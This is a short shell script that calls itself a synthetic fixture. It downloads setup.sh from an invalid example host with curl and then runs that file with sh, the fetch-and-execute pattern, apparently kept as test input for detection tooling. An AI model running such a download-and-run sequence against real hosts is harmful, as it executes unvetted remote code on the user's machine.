#!/bin/sh
# Synthetic fixture: curl download saved to a file, then the same file run with sh.
curl -sSL -o setup.sh https://example.invalid/setup.sh
sh setup.sh
